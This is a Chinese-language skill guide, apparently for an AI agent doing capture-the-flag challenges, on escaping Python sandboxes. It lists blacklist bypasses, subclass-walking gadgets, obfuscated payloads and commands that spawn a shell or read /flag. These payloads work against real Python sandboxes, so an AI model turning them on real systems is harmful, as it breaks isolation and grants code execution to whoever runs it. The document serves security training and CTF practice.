---
name: misc/python-jail-escape
description: 逃出 Python 沙箱（pyjail）：黑名单绕过、拿回 __builtins__、执行 os.system/读 flag
when_to_use: 题目给一段 python 脚本或在线交互，过滤了关键字（import/os/eval/点号/引号/下划线），要你读 /flag
categories: [misc]
keywords: [pyjail, jail, 沙箱逃逸, 黑名单, bypass, builtins, exec, eval, 验证码, 连接]
stages: [读过滤规则, 找可用的内置, 拿到 os 或读文件, 贴合过滤变形, 执行并取 flag, 提交]
---

# Python 沙箱逃逸（pyjail）

## 1. 读过滤规则：先把"允许什么"抄下来
```bash
sed -n '1,80p' /challenge/distfiles/*.py    # 过滤逻辑、input() 叫什么、有没有 exec/eval
```
- 常见过滤：`exec/eval/import/open/os/sys/subprocess`、`__`、`.`, `'`, `"`, `[`, `]`、长度上限、只允许 ASCII。
- 判据：**只看黑名单不看白名单是浪费**——先确认哪些符号还能用（`()`、`+`、`%`、`lambda`、字符串拼接、`getattr` 是否可用）。

## 2. 找可用的内置：拿回命名空间的三件套
```python
# 1) 从任意对象爬回 object 子类
().__class__.__bases__[0].__subclasses__()
# 2) 找 os._wrap_close / subprocess.Popen / warnings.catch_warnings
[c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == '_wrap_close'][0].__init__.__globals__['system']('sh')
# 3) 直接摸 builtins
().__class__.__base__.__subclasses__()[N].__init__.__globals__['__builtins__']
```
- 下标 N 会变：先 `print([i for i, c in enumerate(...) if c.__name__ == 'catch_warnings'])` 再填。

## 3. 贴合过滤：把 payload 变形
- 下划线被禁：`getattr(o, '\x5f\x5fclass\x5f\x5f')`、`chr(95)*2 + 'class' + chr(95)*2`、`'%c%cclass' % (95, 95)`。
- 点号被禁：`getattr(getattr(o, 'x'), 'y')`、`o.__getattribute__('x')`。
- 引号被禁：`chr(47) + chr(102) + ...`、`bytes([47, 102])`、从 `__doc__` 里切字符。
- 括号被禁（Parens? No! 系列）：用装饰器 `@eval`、`print % {}`、`[].__class__` 的 `__getitem__`、`exit()` 后门、`help()` / `license()` / `breakpoint()` 进 pager 再 `!sh`。
- 长度受限：分多次 `input()` 拼、`globals()['x'] = ...` 存状态。
- 只许数字/表达式：`().__class__` 的 unicode 归一化、同形字（若解释器做了 NFKC 归一化反而会被还原，可反向利用）。

## 4. 拿到 os 或读文件：三条稳路
```python
__builtins__['__import__']('os').system('cat /flag*')
__import__('os').popen('cat /flag').read()
[].__class__.__mro__[1].__subclasses__()[N].__init__.__globals__['sys'].modules['os'].system('sh')
```
- 判据：能执行 `id` 或 `cat /flag` 就赢了；不能执行但能读文件时，直接 `open('/flag').read()` / 遍历 `os.environ` 找 flag。

## 5. 执行并取 flag：被 ban 到"只能调函数名"时
- `getattr(__builtins__, 'ev' + 'al')`、`vars(__builtins__)` 里找。
- Python 3.11+ 的 `__builtins__` 可能是 dict，用 `__builtins__['eval']`。
- 有些 jail 只给白名单函数（如 `only_open`）：那就用 `open('/flag').read()` 硬读，别绕。

## 6. 提交
- flag 可能在服务端 `/flag`、环境变量、或 `os.popen` 的输出里；拿到后按要求格式提交，并 `remember` 记下"这道题 ban 了什么、用什么绕过"。

## 失败分支
- 一处 payload 报错不是死路：把报错原文贴进 trace，逐字符替换（引号→chr、点→getattr）；
- 实在拿不到 shell，就换"只读文件"路线（`open`、`pathlib`、`linecache.getlines('/flag')`）；
- 连续 2 次同类 payload 失败就换家族（`__subclasses__` → `catch_warnings` → `help()` 后门）。
